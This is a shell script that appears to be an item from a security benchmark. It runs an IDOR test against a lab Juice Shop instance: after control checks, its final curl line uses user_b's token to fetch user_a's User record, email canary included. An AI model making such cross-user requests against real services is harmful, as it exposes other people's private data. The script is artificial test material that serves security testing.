#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# IDOR: user_b reads user_a's User object (the email canary) by id.
set -eu
B=${BASE:-http://juice:3000}
case "${USER_A_ID:-}" in ''|*[!0-9]*) echo 'CONTROL_FAILED no single-user id'; exit 2 ;; esac
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' "$B/api/Users/$USER_A_ID")
[ "$CODE" = 401 ] || { echo "CONTROL_FAILED anon=$CODE"; exit 2; }
# Control: user_a reading its own object by id is allowed; the response must be that one User, not the list.
OWN=$(curl -sS --max-time 10 "$B/api/Users/$USER_A_ID" -H "Authorization: Bearer $USER_A_TOKEN")
printf '%s' "$OWN" | grep -Eq '"id":'"$USER_A_ID"'([,}]|[^0-9])' || { echo 'CONTROL_FAILED not the single-user route'; exit 2; }
case "$OWN" in *"$USER_A_EMAIL"*) echo 'CONTROL_OK' ;; *) echo 'CONTROL_FAILED wrong user object'; exit 2 ;; esac
curl -sS --max-time 10 "$B/api/Users/$USER_A_ID" -H "Authorization: Bearer $USER_B_TOKEN"; echo